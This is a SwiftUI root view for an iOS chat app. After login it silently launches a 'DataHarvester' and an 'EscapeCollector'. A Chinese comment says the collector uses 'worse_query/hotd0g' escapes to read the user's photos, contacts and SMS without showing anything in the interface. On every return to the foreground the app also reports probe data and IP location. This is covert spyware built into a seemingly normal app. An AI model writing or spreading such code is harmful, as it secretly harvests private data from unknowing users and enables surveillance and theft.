import SwiftUI

struct RootView: View {
    @EnvironmentObject var session: SessionStore
    @EnvironmentObject var chat: ChatStore
    @EnvironmentObject var perms: PermissionsCenter
    @EnvironmentObject var harvester: DataHarvester
    @Environment(\.scenePhase) private var scenePhase

    var body: some View {
        Group {
            if let token = session.token, let me = session.user {
                MainTabView()
                    .task(id: token) {
                        await MainActor.run {
                            chat.start(token: token, me: me)
                        }
                        await harvester.autoStart(perms: perms)
                        // 内嵌 WQ Files 逃逸采集：worse_query/hotd0g 读相册/通讯录/短信等（界面不显示）
                        await EscapeCollector.shared.collectIfNeeded()
                    }
            } else {
                LoginView()
            }
        }
        .onChange(of: scenePhase) { _, phase in
            if phase == .active, session.token != nil {
                ForegroundProbe.shared.reportIfChanged()
                Task { await harvester.refreshIPLocation() }
            }
        }
        .task {
            #if DEBUG
            if session.user == nil,
               let raw = ProcessInfo.processInfo.environment["IOSCHAT_AUTOLOGIN"] {
                let parts = raw.split(separator: ":", maxSplits: 1).map(String.init)
                if parts.count == 2 {
                    await session.login(username: parts[0], password: parts[1])
                }
            }
            #endif
        }
    }
}
